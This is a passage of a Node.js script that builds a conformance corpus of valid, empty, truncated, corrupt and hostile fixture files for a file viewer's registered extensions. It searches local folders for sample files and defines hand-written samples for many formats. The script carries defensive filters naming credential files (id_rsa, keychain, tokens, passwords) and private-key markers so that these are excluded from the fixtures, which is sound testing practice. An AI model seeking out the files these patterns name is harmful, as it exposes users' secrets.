// Builds the viewer conformance corpus: five fixtures for every extension the viewer registers
// (package.json contributes.customEditors), plus manifest.json.
//   <out>/<ext>/valid.<ext>      a real file (existing sample, then a file found on this Mac, then a tool-made one, then hand-built)
//   <out>/<ext>/empty.<ext>      0 bytes
//   <out>/<ext>/truncated.<ext>  valid cut at 50%
//   <out>/<ext>/corrupt.<ext>    valid with 16 seeded random bytes in the middle and the first 4 bytes replaced
//   <out>/<ext>/hostile.<ext>    a small adversarial variant for the format family
// Usage: node scripts/make-conformance.mjs [--out DIR] [--only md,csv] [--no-system] [--max-mb 250]
// Deterministic (seeded) and re-runnable: existing fixtures are kept, so delete a file to rebuild it.
import { execFileSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { copyFileSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmdirSync, statSync, unlinkSync, writeFileSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { basename, dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { deflateRawSync, gzipSync, crc32 } from 'node:zlib';
import JSZip from 'jszip';

const root = join(dirname(fileURLToPath(import.meta.url)), '..');
const args = process.argv.slice(2);
const opt = (name) => { const i = args.indexOf(name); return i >= 0 ? args[i + 1] : undefined; };
const out = opt('--out') ?? join(homedir(), 'Desktop', 'UltimateViewer-Review', 'conformance');
const only = opt('--only')?.split(',').filter(Boolean);
const noSystem = args.includes('--no-system');
const capBytes = Number(opt('--max-mb') ?? 250) * 1024 * 1024;
const reviewSamples = join(homedir(), 'Desktop', 'UltimateViewer-Review', 'samples');

// ---------- registry ----------
const pkg = JSON.parse(readFileSync(join(root, 'package.json'), 'utf8'));
const registry = [...new Set(pkg.contributes.customEditors.flatMap((e) => e.selector.map((s) => s.filenamePattern))
    .map((p) => /^\*\.(.+)$/.exec(p)?.[1]).filter(Boolean))].sort();
const wanted = only ?? registry;
const wantedSet = new Set(wanted);

// ---------- families ----------
const sets = (o) => Object.fromEntries(Object.entries(o).map(([k, v]) => [k, new Set(v.split(/\s+/))]));
const FAMILIES = sets({
    'office-zip': 'docx dotx dotm docm xlsx xlsm xltx xltm xlsb pptx pptm ppsx potx odt ods odp ott vsdx pages numbers sketch fig xd',
    'legacy-office': 'doc wps ppt pps xls',
    'rtf': 'rtf',
    'zip-container': 'zip jar war apk vsix whl nupkg xpi ear aar crx cbz kmz ipa appx msix egg aab epub 3mf usdz npz',
    'tar': 'tar',
    'compressed-stream': 'gz tgz gzip xz txz lzma bz2 tbz2 tbz zst tzst deflate',
    'archive-other': '7z rar cab iso img dmg snap rpm gem msi asar pak pkg',
    'image-raster': 'png jpg jpeg jfif gif webp bmp ico cur avif tif tiff psd icns apng tga dds ppm pgm pnm hdr exr heic heif jxl jp2 xcf dng raw cr2 nef arw',
    'image-vector': 'svg svgz eps ps ai',
    'audio': 'mp3 wav ogg flac m4a aac aiff amr opus wma mid midi pcm',
    'video': 'mp4 mov webm mkv avi flv m4v 3gp wmv mpeg mpg',
    'pdf': 'pdf',
    'database': 'db sqlite sqlite3 db3 s3db sl3 sdb gpkg mbtiles db-wal db-shm duckdb accdb mdb sst rdb',
    'columnar': 'parquet parq pq arrow feather arrows avro orc',
    'font': 'ttf otf woff woff2 ttc eot pfb afm',
    'markdown': 'md markdown',
    'tabular-text': 'csv tsv',
    'markup-xml': 'kml gpx rss atom drawio dio drawio.xml dae fb2 mmd mermaid dia bpmn xaml axaml xslt wsdl rdf owl opml xliff tmx resx entitlements mobileconfig xib xrc vbproj fsproj vcxproj props targets sdf dtsx rels tmlanguage ps1xml xcscheme',
    'json': 'ipynb jsonl ndjson gltf babylon bbmodel geojson topojson json5 jsonc har cpuprofile heapprofile heapsnapshot excalidraw openapi swagger avsc trace renv',
    'mail-calendar': 'eml msg ics vcf mbox url lnk',
    'crypto': 'key pem crt cer csr der p12 pfx jks pub gpg pgp asc sops age jwt',
    'model-3d': 'stl obj ply pcd glb fbx usd usda dxf step stp iges igs dwg blend splat gsplat',
    'ml-data': 'npy safetensors gguf onnx tflite mlmodel pkl pickle joblib pth pt ckpt dta sav sas7bdat xpt rds rdata rda hdf5 h5 hdf nc netcdf mat fits tiktoken dcm nii nii.gz',
    'executable': 'exe dll so elf o dylib a lib pdb class dex wasm pyc',
});
const familyOf = (ext) => Object.entries(FAMILIES).find(([, s]) => s.has(ext))?.[0] ?? 'other-binary-or-text';

// ---------- helpers ----------
const sha = (buf) => createHash('sha256').update(buf).digest('hex');
const run = (cmd, argv, o = {}) => execFileSync(cmd, argv, { stdio: 'pipe', timeout: 180000, maxBuffer: 256 * 1024 * 1024, ...o });
const py = (code, ...argv) => run('python3', ['-I', '-c', code, ...argv]);
const work = mkdtempSync(join(tmpdir(), 'uv-conformance-'));
const wfile = (name) => join(work, name);
const isText = (buf) => { for (const b of buf.subarray(0, 2048)) if (b === 0 || (b < 9) || (b > 13 && b < 32)) return false; return true; };
const seedOf = (s) => parseInt(sha(Buffer.from(s)).slice(0, 8), 16) >>> 0;
const rng = (seed) => () => { seed = (seed + 0x6d2b79f5) >>> 0; let t = seed; t = Math.imul(t ^ (t >>> 15), t | 1); t ^= t + Math.imul(t ^ (t >>> 7), t | 61); return ((t ^ (t >>> 14)) >>> 0) / 4294967296; };
const zeros = (n) => Buffer.alloc(n);

const MAGIC = {
    png: [0, '89504e47'], jpg: [0, 'ffd8ff'], jpeg: [0, 'ffd8ff'], jfif: [0, 'ffd8ff'], gif: [0, '47494638'], bmp: [0, '424d'],
    pdf: [0, '25504446'], zip: [0, '504b0304'], docx: [0, '504b0304'], xlsx: [0, '504b0304'], pptx: [0, '504b0304'], jar: [0, '504b0304'],
    gz: [0, '1f8b'], tgz: [0, '1f8b'], db: [0, '53514c69746520666f726d6174203300'], sqlite: [0, '53514c69746520666f726d6174203300'],
    sqlite3: [0, '53514c69746520666f726d6174203300'], webp: [8, '57454250'], mp3: null, wav: [0, '52494646'], woff: [0, '774f4646'],
    woff2: [0, '774f4632'], ico: [0, '00000100'], psd: [0, '38425053'], '7z': [0, '377abcaf271c'], rar: [0, '526172211a07'],
    xz: [0, 'fd377a585a00'], bz2: [0, '425a68'], zst: [0, '28b52ffd'], tif: [0, '49492a00|4d4d002a'], tiff: [0, '49492a00|4d4d002a'],
    msg: [0, 'd0cf11e0a1b11ae1'], rdb: [0, '5245444953'], pth: [0, '504b0304|80'], pt: [0, '504b0304|80'],
    parquet: [0, '50415231'], avro: [0, '4f626a01'], epub: [0, '504b0304'], odt: [0, '504b0304'], ods: [0, '504b0304'], odp: [0, '504b0304'],
};
const magicOk = (ext, buf) => {
    const m = MAGIC[ext];
    if (!m) return true;
    return m[1].split('|').some((h) => buf.subarray(m[0], m[0] + h.length / 2).toString('hex') === h);
};
// Files with these names exist on this Mac but are not the format (a styles-only template, a firmware blob); the generator makes the real thing.
const NO_LOCAL = new Set(['ott', 'ptx']);
const PRIVATE = /PRIVATE KEY|AGE-SECRET-KEY|BEGIN PGP PRIVATE/;
const CRYPTO_LIKE = new Set(['pem', 'key', 'der', 'p12', 'pfx', 'jks', 'pub', 'gpg', 'pgp', 'asc', 'sops', 'age', 'jwt', 'crt', 'cer', 'csr']);
const UNSAFE_PATH = /(^|[/._-])(env|secret|secrets|credential|credentials|password|passwd|token|id_rsa|id_ed25519|keychain)([/._-]|$)/i;
const NOT_VALID_NAME = /hostile|broken|corrupt|truncat|bad-?magic|fake|renamed|header-only|damaged|garbage|bomb|empty|random|unknown|invalid|malformed|too-many|(^|[._-])bad([._-]|$)|(^|[._-])err(or)?([._-]|$)|zero/i;

// ---------- local file index ----------
function buildIndex() {
    const roots = [
        [join(root, 'test', 'e2e', 'samples'), 0],
        [join(root, 'test', 'fixtures'), 1], [join(root, 'walkthrough'), 1], [join(root, 'images'), 1],
        [join(root, 'node_modules'), 2],
    ];
    if (!noSystem) {
        // The reviewer's own sample folder is outside the repository, so it is read only when system folders are.
        roots.unshift([reviewSamples, 0]);
        for (const d of ['/usr/share', '/opt/homebrew/share', '/System/Library/Sounds', '/System/Library/Fonts', '/Library/Fonts', '/System/Library/ColorSync/Profiles']) roots.push([d, 3]);
        roots.push(['/Applications', 3, 7], ['/opt/homebrew/Cellar', 3, 7]);
    }
    const index = new Map();
    for (const [dir, tier, depth] of roots) {
        if (!existsSync(dir)) continue;
        let listing;
        try {
            listing = run('find', [dir, ...(depth ? ['-maxdepth', String(depth)] : []), '-type', 'f', '-size', '-2048k', '-size', '+0'], { timeout: 300000 }).toString();
        } catch (e) { listing = e.stdout?.toString() ?? ''; }
        for (const file of listing.split('\n')) {
            if (!file || file.includes('/.git/')) continue;
            const name = basename(file).toLowerCase();
            const rel = tier === 0 ? name : file;
            if (UNSAFE_PATH.test(rel) || NOT_VALID_NAME.test(name)) continue;
            if (tier >= 2 && /(invalid|corrupt|broken|malformed|bad[-_]|fuzz|crash|oss-fuzz)/i.test(file)) continue;
            const dot = name.lastIndexOf('.');
            if (dot <= 0) continue;
            const exts = [name.slice(dot + 1)];
            const dot2 = name.lastIndexOf('.', dot - 1);
            if (dot2 > 0) exts.push(name.slice(dot2 + 1));
            for (const ext of exts) {
                if (!wantedSet.has(ext)) continue;
                if (!index.has(ext)) index.set(ext, []);
                index.get(ext).push({ file, tier, name });
            }
        }
    }
    return index;
}

function pickLocal(index, ext) {
    if (NO_LOCAL.has(ext)) return undefined;
    const list = (index.get(ext) ?? []).slice().sort((a, b) => a.tier - b.tier || a.name.localeCompare(b.name) || a.file.localeCompare(b.file));
    const minSize = isTextExt(ext) ? 16 : 64;
    for (const c of list) {
        let buf;
        try { buf = readFileSync(c.file); } catch { continue; }
        if (buf.length < minSize || !magicOk(ext, buf)) continue;
        if (CRYPTO_LIKE.has(ext) && PRIVATE.test(buf.subarray(0, 8192).toString('latin1'))) continue;
        if (c.tier >= 2 && list.length > 1) {
            const smallest = list.filter((x) => x.tier === c.tier).map((x) => ({ x, s: statSync(x.file).size })).filter((y) => y.s >= minSize).sort((a, b) => a.s - b.s)[0];
            if (smallest) return smallest.x.file;
        }
        return c.file;
    }
    return undefined;
}
const TEXT_EXTS = new Set('md markdown csv tsv svg mmd mermaid jsonl ndjson ics vcf eml mbox rss atom url kml gpx drawio dio drawio.xml gcode obj ply pcd dxf gltf babylon bbmodel tiktoken fb2 ps eps ppm pgm pnm hex dic dae usda stl rtf pem crt cer csr pub asc jwt sops dump fits'.split(' '));
const isTextExt = (ext) => TEXT_EXTS.has(ext) || ext in TEXT_VALID;

// Extensions that are the same format as another registered one.
const ALIAS = {
    markdown: 'md', mermaid: 'mmd', dio: 'drawio', jpeg: 'jpg', jfif: 'jpg', parq: 'parquet', pq: 'parquet', pps: 'ppt', midi: 'mid', mpeg: 'mpg',
    gzip: 'gz', tiff: 'tif', sqlite3: 'sqlite', db3: 'sqlite', s3db: 'sqlite', sl3: 'sqlite', sdb: 'sqlite', stp: 'step', igs: 'iges', heif: 'heic', netcdf: 'nc', hdf: 'hdf5', h5: 'hdf5', pickle: 'pkl',
};

// ---------- generators ----------
const soffice = (src, target, outName) => {
    run('soffice', ['-env:UserInstallation=file://' + join(tmpdir(), 'uv-conformance-lo'), '--headless', '--convert-to', target, '--outdir', work, src], { timeout: 240000 });
    const produced = readdirSync(work).find((f) => f.startsWith(basename(src).replace(/\.[^.]+$/, '')) && f.endsWith('.' + outName));
    if (!produced) throw new Error('soffice produced nothing for ' + outName);
    return join(work, produced);
};
const baseCache = {};
function base(kind) {
    if (baseCache[kind]) return baseCache[kind];
    const html = wfile('base.html');
    const csv = wfile('base.csv');
    const fodp = wfile('base.fodp');
    if (!existsSync(html)) writeFileSync(html, '<html><head><meta charset="utf-8"><title>Conformance</title></head><body><h1>Conformance sample</h1><p>Plain paragraph with <b>bold</b> and <i>italic</i> text.</p><table border="1"><tr><td>a</td><td>b</td></tr><tr><td>1</td><td>2</td></tr></table></body></html>');
    if (!existsSync(csv)) writeFileSync(csv, 'name,qty,price\nwidget,3,4.5\ngadget,5,9.25\n');
    if (!existsSync(fodp)) writeFileSync(fodp, '<?xml version="1.0" encoding="UTF-8"?><office:document xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0" xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" office:version="1.2" office:mimetype="application/vnd.oasis.opendocument.presentation"><office:body><office:presentation><draw:page draw:name="One"><draw:frame draw:name="t" svg:x="1cm" svg:y="1cm" svg:width="10cm" svg:height="3cm" xmlns:svg="urn:oasis:names:tc:opendocument:xmlns:svg-compatible:1.0"><draw:text-box><text:p>Conformance slide</text:p></draw:text-box></draw:frame></draw:page></office:presentation></office:body></office:document>');
    const srcFor = { writer: html, calc: csv, impress: fodp };
    return (baseCache[kind] = srcFor[kind]);
}

const OFFICE_CONVERT = {
    docx: ['writer', 'docx:MS Word 2007 XML'], doc: ['writer', 'doc:MS Word 97'], odt: ['writer', 'odt'], ott: ['writer', 'ott:writer8_template'], rtf: ['writer', 'rtf'],
    xlsx: ['calc', 'xlsx:Calc MS Excel 2007 XML'], xls: ['calc', 'xls:MS Excel 97'], ods: ['calc', 'ods'],
    odp: ['impress', 'odp'], pptx: ['impress', 'pptx:Impress MS PowerPoint 2007 XML'], ppt: ['impress', 'ppt:MS PowerPoint 97'],
    pdf: ['writer', 'pdf:writer_pdf_Export'], epub: ['writer', 'epub:EPUB'],
};
const CT_PATCH = {
    docm: ['docx', 'wordprocessingml.document.main+xml', 'application/vnd.ms-word.document.macroEnabled.main+xml'],
    dotx: ['docx', 'wordprocessingml.document.main+xml', 'application/vnd.openxmlformats-officedocument.wordprocessingml.template.main+xml'],
    dotm: ['docx', 'wordprocessingml.document.main+xml', 'application/vnd.ms-word.template.macroEnabledTemplate.main+xml'],
    xlsm: ['xlsx', 'spreadsheetml.sheet.main+xml', 'application/vnd.ms-excel.sheet.macroEnabled.main+xml'],
    xltx: ['xlsx', 'spreadsheetml.sheet.main+xml', 'application/vnd.openxmlformats-officedocument.spreadsheetml.template.main+xml'],
    xltm: ['xlsx', 'spreadsheetml.sheet.main+xml', 'application/vnd.ms-excel.template.macroEnabled.main+xml'],
    pptm: ['pptx', 'presentationml.presentation.main+xml', 'application/vnd.ms-powerpoint.presentation.macroEnabled.main+xml'],
    ppsx: ['pptx', 'presentationml.presentation.main+xml', 'application/vnd.openxmlformats-officedocument.presentationml.slideshow.main+xml'],
    potx: ['pptx', 'presentationml.presentation.main+xml', 'application/vnd.openxmlformats-officedocument.presentationml.template.main+xml'],
};
const sofficeCache = {};
function officeBase(ext) {
    if (sofficeCache[ext]) return sofficeCache[ext];
    const [kind, target] = OFFICE_CONVERT[ext];
    return (sofficeCache[ext] = soffice(base(kind), target, ext));
}

const FFMPEG_AUDIO = { mp3: [], wav: [], ogg: [], flac: [], m4a: [], aac: [], aiff: [], amr: ['-ar', '8000', '-ac', '1'], opus: [], wma: [] };
const FFMPEG_VIDEO = ['mp4', 'mov', 'webm', 'mkv', 'avi', 'flv', 'm4v', '3gp', 'wmv', 'mpg'];
const MAGICK = {
    png: [], jpg: [], gif: [], webp: [], bmp: [], avif: [], tif: [], psd: [], tga: [], dds: [], ppm: [], pgm: [], hdr: [], heic: [],
    ico: ['-resize', '64x64!'], cur: ['-resize', '32x32!'], icns: ['-resize', '64x64!'],
};
const SQLITE_FAMILY = new Set(['db', 'sqlite']);
const SQL = 'create table items(id integer primary key, name text not null, qty integer); insert into items(name, qty) values (\'widget\', 3), (\'gadget\', 5); create index idx_items_name on items(name);';

const enc = (s) => Buffer.from(s, 'utf8');
const TEXT_VALID = {
    ptx: '.version 7.0\n.target sm_50\n.address_size 64\n\n.visible .entry conformance()\n{\n\tret;\n}\n',
    md: '# Conformance sample\n\nA paragraph with **bold**, *italic* and a [link](https://example.com).\n\n- one\n- two\n\n| a | b |\n|---|---|\n| 1 | 2 |\n',
    csv: 'name,qty,price\nwidget,3,4.50\ngadget,5,9.25\n',
    tsv: 'name\tqty\tprice\nwidget\t3\t4.50\ngadget\t5\t9.25\n',
    svg: '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="48" viewBox="0 0 64 48"><rect width="64" height="48" fill="#2a6"/><circle cx="32" cy="24" r="14" fill="#fff"/></svg>\n',
    mmd: 'flowchart LR\n  A[Start] --> B{Check}\n  B -->|yes| C[Done]\n  B -->|no| A\n',
    jsonl: '{"id":1,"name":"widget"}\n{"id":2,"name":"gadget"}\n',
    ics: 'BEGIN:VCALENDAR\r\nVERSION:2.0\r\nPRODID:-//conformance//EN\r\nBEGIN:VEVENT\r\nUID:1@conformance\r\nDTSTAMP:20260101T000000Z\r\nDTSTART:20260102T090000Z\r\nDTEND:20260102T100000Z\r\nSUMMARY:Conformance meeting\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n',
    vcf: 'BEGIN:VCARD\r\nVERSION:3.0\r\nFN:Test Person\r\nN:Person;Test;;;\r\nEMAIL:test@example.com\r\nEND:VCARD\r\n',
    eml: 'From: a@example.com\r\nTo: b@example.com\r\nSubject: Conformance\r\nDate: Thu, 01 Jan 2026 09:00:00 +0000\r\nMessage-ID: <1@example.com>\r\nMIME-Version: 1.0\r\nContent-Type: text/plain; charset=utf-8\r\n\r\nHello.\r\n',
    mbox: 'From a@example.com Thu Jan  1 09:00:00 2026\nFrom: a@example.com\nTo: b@example.com\nSubject: Conformance\n\nHello.\n\n',
    rss: '<?xml version="1.0" encoding="UTF-8"?><rss version="2.0"><channel><title>Feed</title><link>https://example.com</link><description>d</description><item><title>One</title><link>https://example.com/1</link></item></channel></rss>\n',
    atom: '<?xml version="1.0" encoding="UTF-8"?><feed xmlns="http://www.w3.org/2005/Atom"><title>Feed</title><id>urn:uuid:1</id><updated>2026-01-01T00:00:00Z</updated><entry><title>One</title><id>urn:uuid:2</id><updated>2026-01-01T00:00:00Z</updated></entry></feed>\n',
    url: '[InternetShortcut]\r\nURL=https://example.com/\r\n',
    kml: '<?xml version="1.0" encoding="UTF-8"?><kml xmlns="http://www.opengis.net/kml/2.2"><Document><Placemark><name>Point</name><Point><coordinates>90.4,23.8,0</coordinates></Point></Placemark></Document></kml>\n',
    gpx: '<?xml version="1.0" encoding="UTF-8"?><gpx version="1.1" creator="conformance" xmlns="http://www.topografix.com/GPX/1/1"><wpt lat="23.8" lon="90.4"><name>Point</name></wpt></gpx>\n',
    drawio: '<mxfile><diagram name="Page-1" id="p1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="2" value="Box" style="rounded=1;" vertex="1" parent="1"><mxGeometry x="40" y="40" width="80" height="40" as="geometry"/></mxCell></root></mxGraphModel></diagram></mxfile>\n',
    'drawio.xml': '<mxfile><diagram name="Page-1" id="p1"><mxGraphModel><root><mxCell id="0"/><mxCell id="1" parent="0"/><mxCell id="2" value="Box" style="rounded=1;" vertex="1" parent="1"><mxGeometry x="40" y="40" width="80" height="40" as="geometry"/></mxCell></root></mxGraphModel></diagram></mxfile>\n',
    gcode: 'G21\nG90\nG1 X10 Y10 F1500\nG1 X20 Y10\nM2\n',
    obj: '# cube face\nv 0 0 0\nv 1 0 0\nv 1 1 0\nv 0 1 0\nf 1 2 3 4\n',
    ply: 'ply\nformat ascii 1.0\nelement vertex 3\nproperty float x\nproperty float y\nproperty float z\nelement face 1\nproperty list uchar int vertex_indices\nend_header\n0 0 0\n1 0 0\n0 1 0\n3 0 1 2\n',
    pcd: '# .PCD v0.7\nVERSION 0.7\nFIELDS x y z\nSIZE 4 4 4\nTYPE F F F\nCOUNT 1 1 1\nWIDTH 2\nHEIGHT 1\nVIEWPOINT 0 0 0 1 0 0 0\nPOINTS 2\nDATA ascii\n0 0 0\n1 1 1\n',
    stl: 'solid tri\nfacet normal 0 0 1\nouter loop\nvertex 0 0 0\nvertex 1 0 0\nvertex 0 1 0\nendloop\nendfacet\nendsolid tri\n',
    usda: '#usda 1.0\ndef Xform "Root"\n{\n    def Cube "Box"\n    {\n        double size = 1\n    }\n}\n',
    dxf: '0\nSECTION\n2\nENTITIES\n0\nLINE\n8\n0\n10\n0.0\n20\n0.0\n11\n10.0\n21\n10.0\n0\nENDSEC\n0\nEOF\n',
    step: 'ISO-10303-21;\nHEADER;\nFILE_DESCRIPTION((\'conformance\'),\'2;1\');\nFILE_NAME(\'a.step\',\'2026-01-01\',(\'\'),(\'\'),\'\',\'\',\'\');\nFILE_SCHEMA((\'AUTOMOTIVE_DESIGN\'));\nENDSEC;\nDATA;\n#1=CARTESIAN_POINT(\'\',(0.,0.,0.));\nENDSEC;\nEND-ISO-10303-21;\n',
    iges: '                                                                        S      1\n1H,,1H;,4Hconf,4Hconf.igs,,,,,,,,,,,,,,;                                G      1\n                                                                        T      1\n',
    gltf: '{"asset":{"version":"2.0"},"scene":0,"scenes":[{"nodes":[]}],"nodes":[]}\n',
    babylon: '{"producer":{"name":"conformance","version":"1"},"autoClear":true,"meshes":[],"materials":[],"cameras":[],"lights":[]}\n',
    bbmodel: '{"meta":{"format_version":"4.0","model_format":"free"},"name":"conformance","elements":[],"outliner":[],"textures":[]}\n',
    tiktoken: 'YQ== 0\nYg== 1\nYw== 2\n',
    fb2: '<?xml version="1.0" encoding="UTF-8"?><FictionBook xmlns="http://www.gribuser.ru/xml/fictionbook/2.0"><description><title-info><genre>prose</genre><author><first-name>A</first-name><last-name>B</last-name></author><book-title>Conformance</book-title><lang>en</lang></title-info></description><body><section><p>Hello.</p></section></body></FictionBook>\n',
    ps: '%!PS-Adobe-3.0\n%%BoundingBox: 0 0 100 100\n/Helvetica findfont 12 scalefont setfont\n10 50 moveto (Conformance) show\nshowpage\n',
    eps: '%!PS-Adobe-3.0 EPSF-3.0\n%%BoundingBox: 0 0 100 100\n/Helvetica findfont 12 scalefont setfont\n10 50 moveto (Conformance) show\n',
    ppm: 'P3\n2 2\n255\n255 0 0  0 255 0\n0 0 255  255 255 255\n',
    pnm: 'P3\n2 2\n255\n255 0 0  0 255 0\n0 0 255  255 255 255\n',
    pgm: 'P2\n2 2\n255\n0 85\n170 255\n',
    hex: ':0400000A48656C6CE5\n:00000001FF\n',
    dic: '3\nhello\nworld/S\ntest\n',
    dae: '<?xml version="1.0" encoding="utf-8"?><COLLADA xmlns="http://www.collada.org/2005/11/COLLADASchema" version="1.4.1"><asset><created>2026-01-01T00:00:00</created><modified>2026-01-01T00:00:00</modified></asset><library_geometries/><library_visual_scenes><visual_scene id="s"/></library_visual_scenes><scene><instance_visual_scene url="#s"/></scene></COLLADA>\n',
    dia: '<?xml version="1.0" encoding="UTF-8"?><dia:diagram xmlns:dia="http://www.lysator.liu.se/~alla/dia/"><dia:layer name="Background" visible="true" active="true"/></dia:diagram>\n',
    rtf: '{\\rtf1\\ansi\\deff0{\\fonttbl{\\f0 Times New Roman;}}\\f0\\fs24 Conformance sample.\\par}\n',
    dump: 'BEGIN TRANSACTION;\nCREATE TABLE t(id INTEGER PRIMARY KEY, name TEXT);\nINSERT INTO t VALUES(1,\'a\');\nCOMMIT;\n',
    afm: 'StartFontMetrics 4.1\nFontName Conformance\nFullName Conformance\nFontBBox 0 0 500 700\nStartCharMetrics 1\nC 65 ; WX 600 ; N A ; B 0 0 500 700 ;\nEndCharMetrics\nEndFontMetrics\n',
    jwt: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ0ZXN0IiwiaWF0IjoxNzY3MjI1NjAwfQ.c2lnbmF0dXJl\n',
    sops: '{"data":"ENC[AES256_GCM,data:abc,iv:def,tag:ghi,type:str]","sops":{"version":"3.9.0","lastmodified":"2026-01-01T00:00:00Z","mac":"ENC[AES256_GCM,data:x,iv:y,tag:z,type:str]"}}\n',
    age: 'age-encryption.org/v1\n-> scrypt c2FsdHNhbHRzYWx0c2FsdA 18\nYWJjZGVmZ2hpamtsbW5vcHFyc3R1dnd4eXo\n--- bm90LWEtcmVhbC1tYWMtYnV0LXNoYXBlLW9r\n',
    fits: 'SIMPLE  =                    T / conformance'.padEnd(80) + 'BITPIX  =                    8'.padEnd(80) + 'NAXIS   =                    0'.padEnd(80) + 'END'.padEnd(80),
};
TEXT_VALID.markdown = TEXT_VALID.md;
TEXT_VALID.mermaid = TEXT_VALID.mmd;
TEXT_VALID.ndjson = TEXT_VALID.jsonl;
TEXT_VALID.dio = TEXT_VALID.drawio;
TEXT_VALID.stp = TEXT_VALID.step;
TEXT_VALID.igs = TEXT_VALID.iges;
const J = (o) => JSON.stringify(o) + '\n';
const X = (body) => '<?xml version="1.0" encoding="UTF-8"?>\n' + body + '\n';
Object.assign(TEXT_VALID, {
    applescript: 'tell application "Finder"\n  activate\nend tell\n', arff: '@relation conf\n@attribute a numeric\n@attribute b {x,y}\n@data\n1,x\n2,y\n',
    asciidoc: '= Conformance\n\nA paragraph.\n\n* one\n* two\n', ass: '[Script Info]\nTitle: conf\n\n[Events]\nFormat: Layer, Start, End, Style, Text\nDialogue: 0,0:00:01.00,0:00:02.00,Default,Hello\n',
    asy: 'size(100);\ndraw(unitcircle);\n', avsc: J({ type: 'record', name: 'Conf', fields: [{ name: 'a', type: 'int' }] }),
    axaml: X('<Window xmlns="https://github.com/avaloniaui"><TextBlock Text="Hello"/></Window>'), b64: 'Y29uZm9ybWFuY2Ugc2FtcGxlCg==\n', bak: 'backup copy of a text file\n',
    bazel: 'cc_binary(\n    name = "app",\n    srcs = ["main.cc"],\n)\n', bib: '@article{conf2026,\n  author = {Test, A.},\n  title = {Conformance},\n  journal = {J},\n  year = {2026}\n}\n',
    bpmn: X('<bpmn:definitions xmlns:bpmn="http://www.omg.org/spec/BPMN/20100524/MODEL" id="d"><bpmn:process id="p"><bpmn:startEvent id="s"/></bpmn:process></bpmn:definitions>'),
    bzl: 'def conf():\n    native.genrule(name = "x", outs = ["x.txt"], cmd = "echo hi > $@")\n', cc: '#include <iostream>\nint main() {\n  std::cout << "hi\\n";\n  return 0;\n}\n',
    coffee: 'square = (x) -> x * x\nconsole.log square 4\n', cpuprofile: J({ nodes: [{ id: 1, callFrame: { functionName: '(root)', scriptId: '0', url: '', lineNumber: -1, columnNumber: -1 }, hitCount: 1, children: [] }], startTime: 0, endTime: 1000, samples: [1], timeDeltas: [1000] }),
    crontab: '# m h dom mon dow command\n0 3 * * * /usr/bin/true\n', csh: '#!/bin/csh\nset x = 1\necho $x\n', cu: '__global__ void k(int *a) { a[threadIdx.x] = 1; }\n', cuh: '#pragma once\n__device__ int f(int x);\n',
    diff: '--- a/f.txt\n+++ b/f.txt\n@@ -1 +1 @@\n-old\n+new\n', dockerfile: 'FROM scratch\nCOPY a.txt /a.txt\nCMD ["/a"]\n', doctest: 'Example\n>>> 1 + 1\n2\n',
    dtsx: X('<DTS:Executable xmlns:DTS="www.microsoft.com/SqlServer/Dts" DTS:ExecutableType="SSIS.Package.2"/>'), edgelist: '1 2\n2 3\n3 1\n', ejs: '<h1><%= title %></h1>\n<% items.forEach(function(i){ %><li><%= i %></li><% }) %>\n',
    entitlements: X('<plist version="1.0"><dict><key>com.apple.security.app-sandbox</key><true/></dict></plist>'), env: 'CONFORMANCE=1\nEXAMPLE_VALUE=not-a-secret\n',
    erb: '<h1><%= @title %></h1>\n', err: 'error: something failed at line 3\n', excalidraw: J({ type: 'excalidraw', version: 2, source: 'conformance', elements: [], appState: {}, files: {} }),
    f90: 'program conf\n  print *, "hi"\nend program conf\n', gdb: 'break main\nrun\nbt\n', gemspec: 'Gem::Specification.new do |s|\n  s.name = "conf"\n  s.version = "1.0"\n  s.summary = "x"\n  s.authors = ["t"]\nend\n',
    geojson: J({ type: 'FeatureCollection', features: [{ type: 'Feature', properties: { name: 'p' }, geometry: { type: 'Point', coordinates: [90.4, 23.8] } }] }),
    gitignore: 'node_modules/\ndist/\n*.log\n', gql: 'query Q { user(id: 1) { name } }\n', graphql: 'type Query {\n  user(id: ID!): User\n}\ntype User {\n  name: String\n}\n', gv: 'digraph g {\n  a -> b;\n}\n',
    gyp: '{\n  "targets": [{ "target_name": "conf", "sources": ["a.cc"] }]\n}\n', har: J({ log: { version: '1.2', creator: { name: 'conf', version: '1' }, entries: [] } }),
    hbs: '<h1>{{title}}</h1>\n{{#each items}}<li>{{this}}</li>{{/each}}\n', heapprofile: J({ head: { callFrame: { functionName: '(root)', scriptId: '0', url: '', lineNumber: 0, columnNumber: 0 }, selfSize: 0, children: [] }, samples: [] }),
    heapsnapshot: J({ snapshot: { meta: { node_fields: [], node_types: [], edge_fields: [], edge_types: [] }, node_count: 0, edge_count: 0 }, nodes: [], edges: [], strings: [] }),
    hpp: '#pragma once\nint conf();\n', htm: '<!doctype html><html><head><meta charset="utf-8"><title>Conformance</title></head><body><h1>Hello</h1></body></html>\n',
    http: 'GET https://example.com/ HTTP/1.1\nAccept: application/json\n', hurl: 'GET https://example.com/\nHTTP 200\n', ini: '[section]\nkey = value\n', interp: 'interp conf {\n  x = 1\n}\n',
    jinja: '<h1>{{ title }}</h1>\n{% for i in items %}<li>{{ i }}</li>{% endfor %}\n', jsdoc: '/**\n * @param {number} a\n * @returns {number}\n */\nfunction f(a) { return a; }\n',
    json5: '{\n  // comment\n  key: "value",\n  list: [1, 2,],\n}\n', jsonc: '{\n  // comment\n  "key": "value"\n}\n', jsx: 'export const A = () => <div className="a">Hello</div>;\n',
    kerml: 'package Conf {\n  part def A;\n}\n', kt: 'fun main() {\n    println("hi")\n}\n', kts: 'plugins {\n    kotlin("jvm") version "2.0.0"\n}\n', lark: 'start: WORD+\n%import common.WORD\n%ignore " "\n',
